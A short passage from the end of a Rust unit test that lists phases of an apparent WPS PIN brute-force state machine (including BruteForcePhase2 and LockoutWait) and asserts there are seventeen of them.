            WpsPhase::BruteForcePhase2,
            WpsPhase::LockoutWait,
            WpsPhase::Done,
        ];
        assert_eq!(phases.len(), 17);
    }
}
